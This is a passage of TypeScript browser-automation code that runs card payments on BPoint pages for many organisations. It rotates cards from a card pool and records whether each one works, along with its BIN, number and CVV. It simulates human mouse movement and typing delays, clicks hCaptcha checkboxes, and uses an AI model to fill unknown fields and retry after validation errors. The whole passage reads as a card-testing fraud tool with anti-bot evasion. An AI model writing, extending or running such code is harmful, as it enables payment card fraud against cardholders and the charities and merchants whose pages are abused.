        } else if ((lower.includes('fullname') || lower.includes('full_name') || lower.includes('name')) && !lower.includes('cardholder')) {
          value = pageValues.fullName; label = 'Full Name';
        } else if (lower.includes('customer') && lower.includes('name')) {
          value = pageValues.customerName; label = 'Customer Name';
        } else if (lower.includes('client') && lower.includes('name')) {
          value = pageValues.clientName; label = 'Client Name';
        } else if (lower.includes('applicant')) {
          value = pageValues.fullName; label = 'Applicant';
        } else if (lower.includes('payer')) {
          value = pageValues.fullName; label = 'Payer';
        } else if (lower.includes('debtor') && lower.includes('name')) {
          value = pageValues.fullName; label = 'Debtor Name';
        } else if (lower.includes('member') && lower.includes('name')) {
          value = pageValues.fullName; label = 'Member Name';
        } else if (lower.includes('address') || lower.includes('street')) {
          value = pageValues.address; label = 'Address';
        } else if (lower.includes('addressline2') || lower.includes('address line 2')) {
          value = pick('addressLine2', pageValues.address); label = 'Address Line 2';
        } else if (lower.includes('suburb')) {
          value = pageValues.suburb; label = 'Suburb';
        } else if (lower.includes('state') && !lower.includes('status') && !lower.includes('estate')) {
          value = pageValues.state; label = 'State';
        } else if (lower.includes('postcode') || lower.includes('post code') || lower.includes('zip')) {
          value = pageValues.postcode; label = 'Postcode';
        } else if (lower.includes('country')) {
          value = pageValues.country; label = 'Country';
        } else if (lower.includes('organisation') || lower.includes('organization') || lower.includes('company')) {
          value = pageValues.organisation; label = 'Organisation';
        } else if (lower.includes('hospital')) {
          value = pageValues.hospital; label = 'Hospital';
        } else if (lower.includes('capacity')) {
          value = pageValues.capacity; label = 'Capacity';
        } else if (lower.includes('infringement') || lower.includes('ticket')) {
          value = pageValues.infringementNumber; label = 'Infringement';
        } else if (lower.includes('date') && lower.includes('birth')) {
          value = pageValues.dob; label = 'DOB';
        } else if (lower.includes('date')) {
          value = pageValues.date; label = 'Date';
        } else if (lower.includes('planned') || lower.includes('giving')) {
          value = pageValues.plannedGivingNumber; label = 'Planned Giving';
        } else if (lower.includes('bridal') || lower.includes('wedding')) {
          value = pageValues.wedding; label = 'Wedding';
        } else if (lower.includes('baptism') || lower.includes('baptised') || (lower.includes('child') && !lower.includes('card'))) {
          value = pageValues.childName; label = 'Child';
        } else if (lower.includes('parent')) {
          value = pageValues.fullName; label = 'Parent';
        } else if (lower.includes('registration') || lower.includes('rego')) {
          value = pageValues.registrationNumber; label = 'Registration';
        } else if (lower.includes('licence') || lower.includes('license')) {
          value = pageValues.licence; label = 'Licence';
        } else if (type === 'tel' || type === 'number') {
          value = pageValues.phone; label = 'Phone (type-based)';
        } else if (type === 'email') {
          value = pageValues.email; label = 'Email (type-based)';
        } else {
          // For truly unknown fields, try a generic numeric value if it looks like a code/number field
          if (lower.includes('code') || lower.includes('number') || lower.includes('no')) {
            value = pageValues.genericCode; label = 'Generic Code/Number';
          } else {
            continue; // Skip unknown text fields
          }
        }

        if (value) {
          // Handle select elements differently — pick the best matching option
          const tagName = await allInputs[i].evaluate((el: HTMLElement) => el.tagName.toLowerCase()).catch(() => 'input');
          if (tagName === 'select') {
            try {
              const options = await allInputs[i].locator('option').all();
              for (const opt of options) {
                const optText = (await opt.innerText()).toLowerCase();
                if (optText.includes('visa') || optText.includes('mastercard') || optText.includes('card')) continue;
                if (optText.includes(label.toLowerCase()) || optText.includes(value.toLowerCase())) {
                  await allInputs[i].selectOption({ label: await opt.innerText() });
                  log(`Selected ${label}: ${await opt.innerText()}`, 'debug');
                  filled.push(label);
                  break;
                }
              }
              // If no match, select first non-empty option
              if (!filled.includes(label)) {
                for (const opt of options) {
                  const optVal = await opt.getAttribute('value') || '';
                  if (optVal && optVal !== '') {
                    await allInputs[i].selectOption({ value: optVal });
                    log(`Selected ${label}: ${await opt.innerText()} (first option)`, 'debug');
                    filled.push(label);
                    break;
                  }
                }
              }
            } catch {}
          } else {
            await allInputs[i].fill(value);
            log(`Filled ${label}: ${id || name || placeholder || `#${i}`} = "${value.slice(0, 20)}"`, 'debug');
            filled.push(label);
          }
        }
      } catch {}
    }
  } catch {}

  // ── AI-powered field classification for any remaining unfilled fields ──
  if (isAIEnabled()) {
    try {
      const { ctx: aiCtx } = await findFormContext(page);
      const allInputsAi = await aiCtx.locator('input[type="text"], input[type="tel"], input[type="email"], input[type="number"], select, textarea').all();
      const unknownFields: { index: number; info: FieldInfo }[] = [];

      for (let i = 0; i < allInputsAi.length; i++) {
        try {
          const isVisible = await allInputsAi[i].isVisible({ timeout: 200 }).catch(() => false);
          if (!isVisible) continue;
          const currentVal = await allInputsAi[i].inputValue().catch(() => '');
          if (currentVal !== '') continue; // Already filled

          const placeholder = await allInputsAi[i].getAttribute('placeholder') || '';
          const name = await allInputsAi[i].getAttribute('name') || '';
          const id = await allInputsAi[i].getAttribute('id') || '';
          const type = await allInputsAi[i].getAttribute('type') || '';
          const lower = (placeholder + ' ' + name + ' ' + id).toLowerCase();

          // Skip card fields and hidden fields
          if (lower.includes('cardnumber') || lower.includes('card_number') || lower.includes('cvn') ||
              lower.includes('cvv') || lower.includes('cvc') || lower.includes('expirymonth') ||
              lower.includes('expiryyear') || lower.includes('cardholder') || lower.includes('nameoncard')) continue;
          if (type === 'hidden') continue;

          unknownFields.push({
            index: i,
            info: { placeholder, name, id, type },
          });
        } catch {}
      }

      if (unknownFields.length > 0) {
        log(`[AI] Classifying ${unknownFields.length} unknown field(s) with AI...`, 'info');
        const aiResult = await classifyUnknownFields(
          unknownFields.map(f => f.info),
          config.organisation,
          filled
        );

        if (aiResult && aiResult.size > 0) {
          for (const [idx, classification] of aiResult) {
            const fieldInfo = unknownFields.find(f => f.index === idx);
            if (!fieldInfo || !classification.value || classification.fieldKey === 'unknown') continue;

            try {
              const el = allInputsAi[fieldInfo.index];
              const tagName = await el.evaluate((e: HTMLElement) => e.tagName.toLowerCase()).catch(() => 'input');
              if (tagName === 'select') {
                const options = await el.locator('option').all();
                for (const opt of options) {
                  const optText = (await opt.innerText()).toLowerCase();
                  if (optText.includes(classification.value.toLowerCase()) || optText.includes(classification.fieldKey.toLowerCase())) {
                    await el.selectOption({ label: await opt.innerText() });
                    filled.push(`[AI] ${classification.fieldKey}`);
                    log(`[AI] Selected ${classification.fieldKey} (confidence: ${classification.confidence}) — ${classification.reasoning}`, 'success');
                    break;
                  }
                }
              } else {
                await el.fill(classification.value);
                filled.push(`[AI] ${classification.fieldKey}`);
                log(`[AI] Filled ${classification.fieldKey} = "${classification.value.slice(0, 20)}" (confidence: ${(classification.confidence * 100).toFixed(0)}%) — ${classification.reasoning}`, 'success');
              }
            } catch (e: any) {
              log(`[AI] Failed to fill field ${fieldInfo.info.id || fieldInfo.info.name}: ${e.message}`, 'debug');
            }
          }
        } else {
          log(`[AI] No classifications returned for unknown fields`, 'debug');
        }
      }
    } catch (e: any) {
      log(`[AI] Field classification pass failed: ${e.message}`, 'debug');
    }
  }

  return { filled, missed };
}

// Click hCaptcha checkbox if present on the page (inside iframe or direct container)
async function clickHcaptchaCheckbox(page: Page): Promise<boolean> {
  try {
    // hCaptcha is often rendered in an iframe; try to find the checkbox inside known frames
    const frames = page.frames();
    for (const frame of frames) {
      try {
        const checkbox = frame.locator('.h-captcha-checkbox, .checkbox, #checkbox').first();
        if (await checkbox.isVisible({ timeout: 2000 }).catch(() => false)) {
          await checkbox.click({ timeout: 3000 });
          log('Clicked hCaptcha checkbox inside iframe', 'success');
          return true;
        }
      } catch {}
    }

    // Fallback: click any visible hCaptcha container on the main page
    const containers = [
      '.h-captcha', '.h-captcha-box', '[data-hcaptcha-widget-id]', 'iframe[src*="hcaptcha"]',
    ];
    for (const sel of containers) {
      try {
        const el = page.locator(sel).first();
        if (await el.isVisible({ timeout: 1000 }).catch(() => false)) {
          await el.click({ timeout: 3000 });
          log('Clicked hCaptcha container on main page', 'success');
          return true;
        }
      } catch {}
    }
  } catch (e: any) {
    log(`hCaptcha click failed: ${e.message}`, 'debug');
  }
  return false;
}

// Wait for hCaptcha challenge iframe to disappear or timeout (manual solve window)
async function waitForHcaptchaResolved(page: Page, maxWaitMs = 15000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < maxWaitMs) {
    try {
      // Challenge iframe typically has a visible overlay with title "Challenge"
      const challengeFrames = page.frames().filter(f => f.url().includes('challenge') || f.url().includes('hcaptcha'));
      const challengeVisible = challengeFrames.length > 0 && await Promise.race([
        challengeFrames[0].locator('body').isVisible({ timeout: 500 }).catch(() => false),
        Promise.resolve(false),
      ]);
      if (!challengeVisible) {
        log('hCaptcha challenge iframe no longer visible', 'success');
        return true;
      }
    } catch {}
    await page.waitForTimeout(1000);
  }
  log('hCaptcha challenge still present after timeout; continuing anyway', 'warning');
  return false;
}

// Click the final payment button, retrying if disabled until timeout
function detectPaymentOutcome(text: string): 'SUCCESS' | 'DECLINED' | 'PROCESSING' | 'PAYMENT_SUBMITTED' | 'SUBMITTED' {
  const t = text.toLowerCase();

  const successIndicators = [
    'thank you', 'payment successful', 'transaction complete', 'transaction successful',
    'payment complete', 'confirmed', 'approved', 'receipt number', 'payment receipt',
    'your payment has been processed', 'successful payment', 'payment accepted',
  ];
  if (successIndicators.some(i => t.includes(i))) return 'SUCCESS';

  const declinedIndicators = [
    'payment declined', 'transaction declined', 'card declined', 'declined',
    'not authorised', 'not authorized', 'payment failed', 'transaction failed',
    'unsuccessful', 'rejected', 'invalid card', 'invalid payment', 'payment error',
    'unable to process', 'could not process', 'error processing', 'try again',
    'incorrect', 'expired card', 'invalid expiry', 'invalid cvn', 'invalid csc',
  ];
  if (declinedIndicators.some(i => t.includes(i))) return 'DECLINED';

  const processingIndicators = [
    'processing', 'pending', 'in progress', 'please wait', 'authorising', 'authorizing',
  ];
  if (processingIndicators.some(i => t.includes(i))) return 'PROCESSING';

  return 'PAYMENT_SUBMITTED';
}

/**
 * AI-enhanced outcome detection. Falls back to heuristic, then asks AI if uncertain.
 */
async function detectPaymentOutcomeAI(text: string, finalUrl: string, organisation: string): Promise<{ outcome: string; reasoning: string }> {
  const heuristicOutcome = detectPaymentOutcome(text);

  // If heuristic is confident, use it
  if (heuristicOutcome === 'SUCCESS' || heuristicOutcome === 'DECLINED' || heuristicOutcome === 'PROCESSING') {
    return { outcome: heuristicOutcome, reasoning: 'Heuristic detection' };
  }

  // Heuristic is uncertain — try AI
  if (isAIEnabled()) {
    const aiResult = await detectOutcomeFromText(text, finalUrl, organisation);
    if (aiResult) {
      log(`[AI] Outcome: ${aiResult.outcome} — ${aiResult.reasoning}`, 'success');
      return { outcome: aiResult.outcome, reasoning: `AI: ${aiResult.reasoning}` };
    }
  }

  return { outcome: heuristicOutcome, reasoning: 'Heuristic (no AI available)' };
}

async function clickFinalPaymentButton(page: Page, timeout = 15000): Promise<boolean> {
  const selectors = [
    '#submitbutton', '#btnProcessPayment', '#btnPay', '#btnSubmitPayment',
    'input[type="submit"][value*="Process Payment"]',
    'button:has-text("Process Payment")',
    'button:has-text("Pay Now")',
    'button:has-text("Submit Payment")',
    'button:has-text("Confirm Payment")',
    'button:has-text("Complete Payment")',
    'input[type="submit"][value*="Pay"]',
  ];
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = page.locator(sel).first();
        const visible = await el.isVisible({ timeout: 500 }).catch(() => false);
        if (!visible) continue;
        // Check if button is enabled
        const disabled = await el.isDisabled().catch(() => false);
        if (disabled) continue;
        await el.click({ timeout: 3000 });
        log(`Clicked final payment button (${sel})`, 'success');
        return true;
      } catch {}
    }
    await page.waitForTimeout(1000);
  }
  return false;
}

// Fill card details if the page has card fields
async function fillCardFields(page: Page, config?: BPointPageConfig): Promise<{ filled: boolean; details: string[] }> {
  const details: string[] = [];

  // Find form context (may be in iframe)
  const { ctx } = await findFormContext(page);

  // Get current card from the pool and detect its type
  const card = config ? await smartSelectCard(config.id, config.organisation) : getCurrentCard();
  const cardType = detectCardType(card.number);
  const cardTypeLabel = cardType === 'visa' ? 'Visa' : 'MasterCard';
  log(`Using card ${currentCardIndex + 1}/${CARD_POOL.length}: ${card.number.slice(0, 6)}****${card.number.slice(-4)} — Type: ${cardType}`, 'info');

  // Step 1: Click card type radio button inside #paymentSection (BPoint inline card forms)
  // BPoint shows card type as radio buttons in a nested div structure inside #paymentSection
  let cardTypeSelected = false;

  // Try #paymentSection radio buttons first (TriCare-style inline forms)
  if (!cardTypeSelected) {
    try {
      // Wait for #paymentSection to fully render
      await ctx.locator('#paymentSection').waitFor({ state: 'visible', timeout: 5000 }).catch(() => {});
      await page.waitForTimeout(2000); // Extra time for dynamic content

      // Look for radios inside #paymentSection that are associated with Visa/MasterCard
      const paymentRadios = ctx.locator('#paymentSection input[type="radio"]');
      const radioCount = await paymentRadios.count();
      log(`Found ${radioCount} radio buttons in #paymentSection`, 'debug');

      if (radioCount === 0) {
        // Debug: dump #paymentSection content to see what's there
        try {
          const sectionHTML = await ctx.locator('#paymentSection').innerHTML().catch(() => 'N/A');
          const sectionText = await ctx.locator('#paymentSection').innerText().catch(() => 'N/A');
          log(`#paymentSection text: ${sectionText.slice(0, 300)}`, 'debug');
          // Check for any radios on the page
          const allRadios = await ctx.locator('input[type="radio"]').count();
          log(`Total radios on page: ${allRadios}`, 'debug');
          // Check for card-related elements
          const cardInputs = await ctx.locator('input[id*="Card" i], input[id*="card" i]').count();
          log(`Card-related inputs on page: ${cardInputs}`, 'debug');
        } catch {}
      }

      for (let i = 0; i < radioCount; i++) {
        const radio = paymentRadios.nth(i);
        // Check the radio's value, id, name, or surrounding label text
        const radioVal = await radio.getAttribute('value') || '';
        const radioId = await radio.getAttribute('id') || '';
        const radioName = await radio.getAttribute('name') || '';
        // Check parent label text
        const labelText = await radio.locator('xpath=ancestor::label').first().innerText().catch(() => '');
        const radioContext = (radioVal + ' ' + radioId + ' ' + radioName + ' ' + labelText).toLowerCase();
        log(`  Radio ${i}: value="${radioVal}" id="${radioId}" label="${labelText.trim()}"`, 'debug');
        if (radioContext.includes(cardType) || radioContext.includes(cardTypeLabel.toLowerCase())) {
          if (await radio.isVisible({ timeout: 500 }).catch(() => false)) {
            await radio.click();
            cardTypeSelected = true;
            log(`Clicked ${cardTypeLabel} radio in #paymentSection`, 'success');
            await page.waitForTimeout(1500); // Wait for card fields to become visible
            break;
          }
        }
      }
    } catch (e: any) {
      log(`#paymentSection radio search failed: ${e.message}`, 'debug');
    }
  }

  // Step 2: Try other card type selection methods if #paymentSection didn't work
  cardTypeSelected = await tryFillSelect(ctx, [
    'select[name*="cardType" i]', 'select[name*="CardType" i]', '#CardType', '#cardType',
    'select[id*="card" i]', 'select[name*="payment" i]',
  ], cardType, 'Card Type');

  // Method 2: Try radio buttons
  if (!cardTypeSelected) {
    cardTypeSelected = await tryClickButton(ctx, [
      `input[type="radio"][value*="${cardType}" i]`,
      `label:has-text("${cardTypeLabel}") input[type="radio"]`,
      `input[type="radio"][id*="${cardType}" i]`,
      `input[type="radio"][name*="${cardType}" i]`,
    ], cardTypeLabel, 2000);
  }

  // Method 3: Try clicking on label/text containing Visa or MasterCard
  if (!cardTypeSelected) {
    cardTypeSelected = await tryClickButton(ctx, [
      `label:has-text("${cardTypeLabel}")`,
      `span:has-text("${cardTypeLabel}")`,
      `a:has-text("${cardTypeLabel}")`,
    ], cardTypeLabel, 2000);
  }

  // Method 4: Try clicking on Visa/MasterCard icon/image
  if (!cardTypeSelected) {
    cardTypeSelected = await tryClickButton(ctx, [
      `img[alt*="${cardTypeLabel}" i]`,
      `img[src*="${cardType}" i]`,
      `img[title*="${cardTypeLabel}" i]`,
      `div[class*="${cardType}" i]`,
      `div[onclick*="${cardType}" i]`,
    ], `${cardTypeLabel} icon`, 2000);
  }

  // Method 5: Try clicking any element containing the card type text
  if (!cardTypeSelected) {
    try {
      const el = ctx.locator(`text=/${cardTypeLabel}/i`).first();
      if (await el.isVisible({ timeout: 1000 })) {
        await el.click();
        cardTypeSelected = true;
      }
    } catch {}
  }

  if (cardTypeSelected) {
    log(`Selected ${cardTypeLabel} card type`, 'success');
    details.push(`Card Type (${cardTypeLabel})`);
  } else {
    log(`Could not find ${cardTypeLabel} card type selector`, 'warning');
  }

  // Card number — BPoint uses #cardnumber (type with human-like delays)
  const cardFilled = await tryTypeField(ctx, [
    '#cardnumber', '#CardNumber', 'input[id="CardNumber"]',
    'input[name*="CardNumber" i]', 'input[name*="cardNumber" i]',
    'input[name*="card_number" i]', 'input[autocomplete="cc-number"]',
    'input[placeholder*="card number" i]', 'input[placeholder*="cardnumber" i]',
  ], card.number, 'Card Number');
  if (cardFilled) details.push('Card Number');
  await randomDelay(300, 800);

  // Expiry month — BPoint uses #expirydatemonth
  const monthFilled = await tryFillSelect(ctx, [
    '#expirydatemonth', '#ExpiryMonth', 'select[name*="expiryMonth" i]', 'select[name*="ExpiryMonth" i]',
    'select[name*="month" i]',
  ], card.expiryMonth, 'Expiry Month') || await tryFillField(ctx, [
    '#expirydatemonth', '#ExpiryMonth', 'input[id="ExpiryMonth"]', 'input[name*="expiryMonth" i]', 'input[placeholder*="MM" i]',
  ], card.expiryMonth, 'Expiry Month');
  if (monthFilled) details.push('Expiry Month');
  await randomDelay(200, 600);

  // Expiry year — BPoint uses #expirydateyear
  const yearFilled = await tryFillSelect(ctx, [
    '#expirydateyear', '#ExpiryYear', 'select[name*="expiryYear" i]', 'select[name*="ExpiryYear" i]',
    'select[name*="year" i]',
  ], card.expiryYear, 'Expiry Year') || await tryFillField(ctx, [
    '#expirydateyear', '#ExpiryYear', 'input[id="ExpiryYear"]', 'input[name*="expiryYear" i]', 'input[placeholder*="YY" i]',
  ], card.expiryYear, 'Expiry Year');
  if (yearFilled) details.push('Expiry Year');
  await randomDelay(200, 600);

  // CVN/CVV — BPoint uses #cvc (type with human-like delays)
  const cvvFilled = await tryTypeField(ctx, [
    '#cvc', '#CVN', '#cvn',
    'input[id="CVN"]', 'input[name*="cvn" i]', 'input[name*="cvv" i]',
    'input[name*="csc" i]', 'input[name*="securityCode" i]',
    'input[placeholder*="CVV" i]', 'input[placeholder*="CVN" i]', 'input[placeholder*="CVC" i]',
  ], card.cvv, 'CVV');
  if (cvvFilled) details.push('CVV');
  await randomDelay(300, 800);

  // Cardholder name — BPoint uses #cardholdername
  const nameFilled = await tryFillField(ctx, [
    '#cardholdername', 'input[name*="cardholder" i]', 'input[name*="CardHolderName" i]',
    'input[name*="nameOnCard" i]', '#nameOnCard',
  ], card.holderName, 'Cardholder Name');
  if (nameFilled) details.push('Cardholder Name');

  // Consider card filled if card number was filled, even if CVV field doesn't exist on some pages
  return { filled: cardFilled, details };
}

// --- Main Processing ---

async function processBPointPage(page: Page, config: BPointPageConfig, totalPages: number, dryRun: boolean = RUNTIME.dryRun): Promise<any> {
  const startTime = Date.now();
  const pageValues = getPageValues(config);
  const result: any = {
    id: config.id,
    organisation: config.organisation,
    url: validateBPointURL(config.url),
    finalUrl: null as string | null,
    pageText: null as string | null,
    timestamp: new Date().toISOString(),
    transaction_date: new Date().toISOString(),
    status: 'UNKNOWN',
    paymentOutcome: 'UNKNOWN',
    cardWorked: null as boolean | null,
    card_last4: null as string | null,
    card_number: null as string | null,
    bin: null as string | null,
    bin_info: null as any,
    card_expiry: null as string | null,
    card_cvv: null as string | null,
    cardholder_name: null as string | null,
    fieldsFilled: [] as string[],
    fieldsMissed: [] as string[],
    cardDetails: [] as string[],
    error: null as string | null,
    screenshotPath: null as string | null,
    duration: '',
  };

  log(`Processing [${config.id}/${totalPages}] ${config.organisation} — ${config.url}`);

  try {
    // Navigate to the BPoint page with retry for transient network failures
    log(`Navigating to ${config.url}...`, 'info');
    const navAttempts = 3;
    let lastNavError = '';
    for (let navAttempt = 0; navAttempt < navAttempts; navAttempt++) {
      try {
        if (navAttempt > 0) {
          log(`Navigation retry ${navAttempt}/${navAttempts} for ${config.url}...`, 'warning');
          await page.waitForTimeout(3000);
        }
        await page.goto(result.url, { waitUntil: 'domcontentloaded', timeout: 30000 });
        lastNavError = '';
        break;
      } catch (e: any) {
        lastNavError = e.message || '';
        const isTransient = lastNavError.includes('ERR_INTERNET_DISCONNECTED') ||
                            lastNavError.includes('ERR_NETWORK_CHANGED') ||
                            lastNavError.includes('ERR_PROXY_CONNECTION_FAILED') ||
                            lastNavError.includes('net::ERR') ||
                            lastNavError.includes('timeout') ||
                            lastNavError.includes('Timeout');
        if (!isTransient || navAttempt === navAttempts - 1) {
          throw e;
        }
        log(`Transient navigation error: ${lastNavError}`, 'warning');
      }
    }
    if (lastNavError) {
      throw new Error(lastNavError);
    }
    await page.waitForTimeout(3000); // Let JS render

    // Human-like mouse movement
    await humanizeMouse(page);

    // Take initial screenshot
    const screenshotPath = path.join(screenshotsDir, `bpoint_${config.id}_initial.png`);
    await page.screenshot({ path: screenshotPath, fullPage: true });
    result.screenshotPath = screenshotPath;

    // Check if page loaded correctly
    const pageTitle = await page.title();
    log(`Page loaded: "${pageTitle}"`, 'success');

    // Wait for form to render (BPoint uses dynamic JS rendering)
    await page.waitForTimeout(3000);

    // Check for error messages on page
    const bodyText = (await page.innerText('body')).toLowerCase();
    if (bodyText.includes('error') && bodyText.includes('page not found')) {
      result.status = 'PAGE_NOT_FOUND';
      result.error = 'Page returned error/not found';
      log(`Page not found or error: ${config.url}`, 'error');
      return result;
    }

    // Fill form fields
    log('Filling form fields...', 'info');
    const { filled, missed } = await fillFormFields(page, config);
    result.fieldsFilled = filled;
    result.fieldsMissed = missed;

    if (filled.length > 0) {
      log(`Filled ${filled.length} fields: ${filled.join(', ')}`, 'success');
    }
    if (missed.length > 0) {
      log(`Missed ${missed.length} fields: ${missed.join(', ')}`, 'warning');
    }

    // Card fields are NOT visible on initial page — they appear after clicking Next
    // The #paymentSection initially shows biller info form; card type radios appear post-submit

    // Take filled form screenshot
    const filledScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_filled.png`);
    await page.screenshot({ path: filledScreenshot, fullPage: true });

    // --- Submit form (single attempt, no retries) ---
    log('Looking for submit button...', 'info');
    const isPaymentsType = config.url.includes('/payments/');
    let submitted = false;

    if (isPaymentsType) {
      // /payments/ pages: try any visible submit button, then form submit
      const { ctx: btnCtx } = await findFormContext(page);
      submitted = await tryClickButton(btnCtx, [
        'input[type="submit"]', 'button[type="submit"]', 'button:has-text("Pay")',
        'button:has-text("Submit")', 'button:has-text("Continue")', '.btn-primary',
      ], 'Payment Submit');
      if (!submitted) {
        try {
          await page.evaluate(() => { document.querySelector('form')?.submit(); });
          submitted = true;
          log('Submitted form via JavaScript', 'info');
        } catch (e: any) { log(`Form submit failed: ${e.message}`, 'warning'); }
      }
    } else {
      // /pay/ pages: use BPoint's #btnValidateCrn when a reference number is expected
      const { ctx: btnCtx } = await findFormContext(page);
      if (config.hasRefNumber) {
        submitted = await tryClickButton(btnCtx, ['#btnValidateCrn'], 'NEXT');
      }
      if (!submitted) {
        // Fallback: generic next/submit button
        submitted = await tryClickButton(btnCtx, [
          'button:has-text("Next")', 'input[type="submit"][value*="Next"]',
          'button:has-text("Submit")', 'input[type="submit"][value*="Submit"]',
          'button:has-text("Pay")', 'input[type="submit"][value*="Pay"]',
          'button:has-text("Continue")', 'button:has-text("Confirm")',
          '.btn-primary', '.btn',
        ], 'Submit');
      }
    }

    if (!submitted) {
      result.status = 'NO_SUBMIT_BUTTON';
      result.error = 'Could not find submit button on page';
      log('No submit button found', 'warning');
    } else {
      log('Submit button clicked, waiting for response...', 'info');
      // Wait for page to settle after submit (network idle or timeout)
      await Promise.race([
        page.waitForLoadState('networkidle', { timeout: 8000 }).catch(() => {}),
        page.waitForTimeout(5000),
      ]);

      // Check if page redirected away from BPoint
      const postSubmitUrl = page.url();
      if (!postSubmitUrl.includes('bpoint.com.au')) {
        log(`Page redirected to non-BPoint URL: ${postSubmitUrl}`, 'warning');
        result.status = 'REDIRECTED';
        result.error = `Redirected to ${postSubmitUrl}`;
        result.finalUrl = postSubmitUrl;
        try {
          result.pageText = (await page.innerText('body')).slice(0, 2000);
        } catch {}
        const redirectScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_redirected.png`);
        await page.screenshot({ path: redirectScreenshot, fullPage: true });
        result.screenshotPath = redirectScreenshot;
      } else {
        // Take post-submit screenshot
      const postSubmitScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_post_submit.png`);
      await page.screenshot({ path: postSubmitScreenshot, fullPage: true });
      result.screenshotPath = postSubmitScreenshot;

      // Check for validation errors on the page
      const postSubmitText = (await page.innerText('body')).toLowerCase();
      const errorSelectors = [
        '.error', '.alert', '.validation-error', '.field-error',
        '#error-message', '.error-message', '.text-danger',
        '[role="alert"]', '.alert-danger', '.alert-error',
      ];
      let errorMessage = '';
      for (const sel of errorSelectors) {
        try {
          const errEl = page.locator(sel).first();
          if (await errEl.isVisible({ timeout: 500 })) {
            errorMessage = await errEl.innerText();
            break;
          }
        } catch {}
      }
      if (!errorMessage && (postSubmitText.includes('not valid') || postSubmitText.includes('incorrect') || postSubmitText.includes('invalid'))) {
        const lines = postSubmitText.split('\n').filter(l => l.includes('not valid') || l.includes('incorrect') || l.includes('invalid') || l.includes('error'));
        if (lines.length > 0) {
          errorMessage = lines[0].trim();
        }
      }

      if (errorMessage) {
        log(`Validation error: ${errorMessage}`, 'error');
        result.error = errorMessage;
        result.status = 'VALIDATION_ERROR';

        // ── AI-powered error correction and retry ──
        if (isAIEnabled()) {
          try {
            log('[AI] Analyzing validation error for correction suggestions...', 'info');
            const { ctx: errCtx } = await findFormContext(page);
            const errorFields: FieldInfo[] = [];
            const errorLocators = await errCtx.locator('input[type="text"], input[type="tel"], input[type="email"], input[type="number"], select, textarea').all();
            const currentValues: Record<string, string> = {};
            for (let i = 0; i < errorLocators.length; i++) {
              try {
                const isVisible = await errorLocators[i].isVisible({ timeout: 200 }).catch(() => false);
                if (!isVisible) continue;
                const placeholder = await errorLocators[i].getAttribute('placeholder') || '';
                const name = await errorLocators[i].getAttribute('name') || '';
                const id = await errorLocators[i].getAttribute('id') || '';
                const type = await errorLocators[i].getAttribute('type') || '';
                const val = await errorLocators[i].inputValue().catch(() => '');
                errorFields.push({ placeholder, name, id, type });
                if (val) currentValues[id || name || `field${i}`] = val;
              } catch {}
            }

            const correction = await suggestErrorCorrection(errorMessage, config.organisation, currentValues, errorFields);
            if (correction && correction.shouldRetry && Object.keys(correction.correctedValues).length > 0) {
              log(`[AI] Correction suggested: ${correction.reasoning}`, 'success');
              log(`[AI] Corrected values: ${JSON.stringify(correction.correctedValues)}`, 'info');

              // Apply corrected values
              for (const [fieldKey, newValue] of Object.entries(correction.correctedValues)) {
                if (!newValue) continue;
                // Try to find the field by id, name, or placeholder
                const matched = await errCtx.locator(`#${fieldKey}, [name="${fieldKey}"], [name*="${fieldKey}" i], [placeholder*="${fieldKey}" i]`).first().isVisible({ timeout: 1000 }).catch(() => false);
                if (matched) {
                  try {
                    await errCtx.locator(`#${fieldKey}, [name="${fieldKey}"], [name*="${fieldKey}" i], [placeholder*="${fieldKey}" i]`).first().fill(newValue);
                    log(`[AI] Corrected ${fieldKey} = "${newValue.slice(0, 20)}"`, 'success');
                  } catch {}
                }
              }

              // Retry submit
              log('[AI] Retrying form submission with corrected values...', 'info');
              const retrySubmitted = await tryClickButton(errCtx, [
                '#btnValidateCrn', 'input[type="submit"]', 'button[type="submit"]',
                'button:has-text("Next")', 'button:has-text("Submit")', 'button:has-text("Pay")',
                'button:has-text("Continue")', '.btn-primary',
              ], 'AI Retry Submit');

              if (retrySubmitted) {
                await Promise.race([
                  page.waitForLoadState('networkidle', { timeout: 8000 }).catch(() => {}),
                  page.waitForTimeout(5000),
                ]);

                // Re-check for errors
                const retryText = (await page.innerText('body')).toLowerCase();
                let retryError = '';
                for (const sel of errorSelectors) {
                  try {
                    const errEl = page.locator(sel).first();
                    if (await errEl.isVisible({ timeout: 500 })) {
                      retryError = await errEl.innerText();
                      break;
                    }
                  } catch {}
                }

                if (!retryError) {
                  log('[AI] Retry succeeded — no validation error', 'success');
                  result.status = 'SUBMITTED';
                  result.error = null;
                  result.aiCorrected = true;

                  // Continue with normal flow (check for card form, etc.)
                  const retryCardVisible = await page.locator('#CardNumber, #cardnumber').first().isVisible({ timeout: 3000 }).catch(() => false);
                  if (retryCardVisible) {
                    log('Card payment form detected after AI correction — filling card details...', 'info');
                    await page.waitForTimeout(1000);
                    const cardResult = await fillCardFields(page, config);
                    result.cardDetails = cardResult.details;
                    if (cardResult.filled) {
                      log(`Card details filled: ${cardResult.details.join(', ')}`, 'success');
                    }

                    if (!dryRun) {
                      const retryPaymentSubmitted = await tryClickButton(page, [
                        '#submitbutton', '#btnReviewPayment',
                        'input[type="submit"][value*="Process"]', 'input[type="submit"][value*="Pay"]',
                        'button:has-text("Process payment")', 'button:has-text("Pay")', 'button:has-text("Submit")',
                      ], 'Process Payment (AI Retry)', 10000);

                      if (retryPaymentSubmitted) {
                        log('Payment button clicked after AI correction, waiting for result...', 'info');
                        await page.waitForTimeout(5000);
                        const hcaptchaClicked = await clickHcaptchaCheckbox(page);
                        if (hcaptchaClicked) {
                          await waitForHcaptchaResolved(page, 15000);
                        }
                        const finalSubmitted = await clickFinalPaymentButton(page, 15000);
                        if (finalSubmitted) {
                          await page.waitForTimeout(15000);
                        }
                        const retryScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_ai_retry_final.png`);
                        await page.screenshot({ path: retryScreenshot, fullPage: true });
                        result.screenshotPath = retryScreenshot;
                        try {
                          result.finalUrl = page.url();
                          result.pageText = (await page.innerText('body')).slice(0, 2000);
                        } catch {}
                        const retryResultText = await page.innerText('body');
                        const { outcome: retryOutcome, reasoning: retryReason } = await detectPaymentOutcomeAI(retryResultText, result.finalUrl || '', config.organisation);
                        result.status = retryOutcome;
                        result.aiReasoning = `AI corrected + ${retryReason}`;
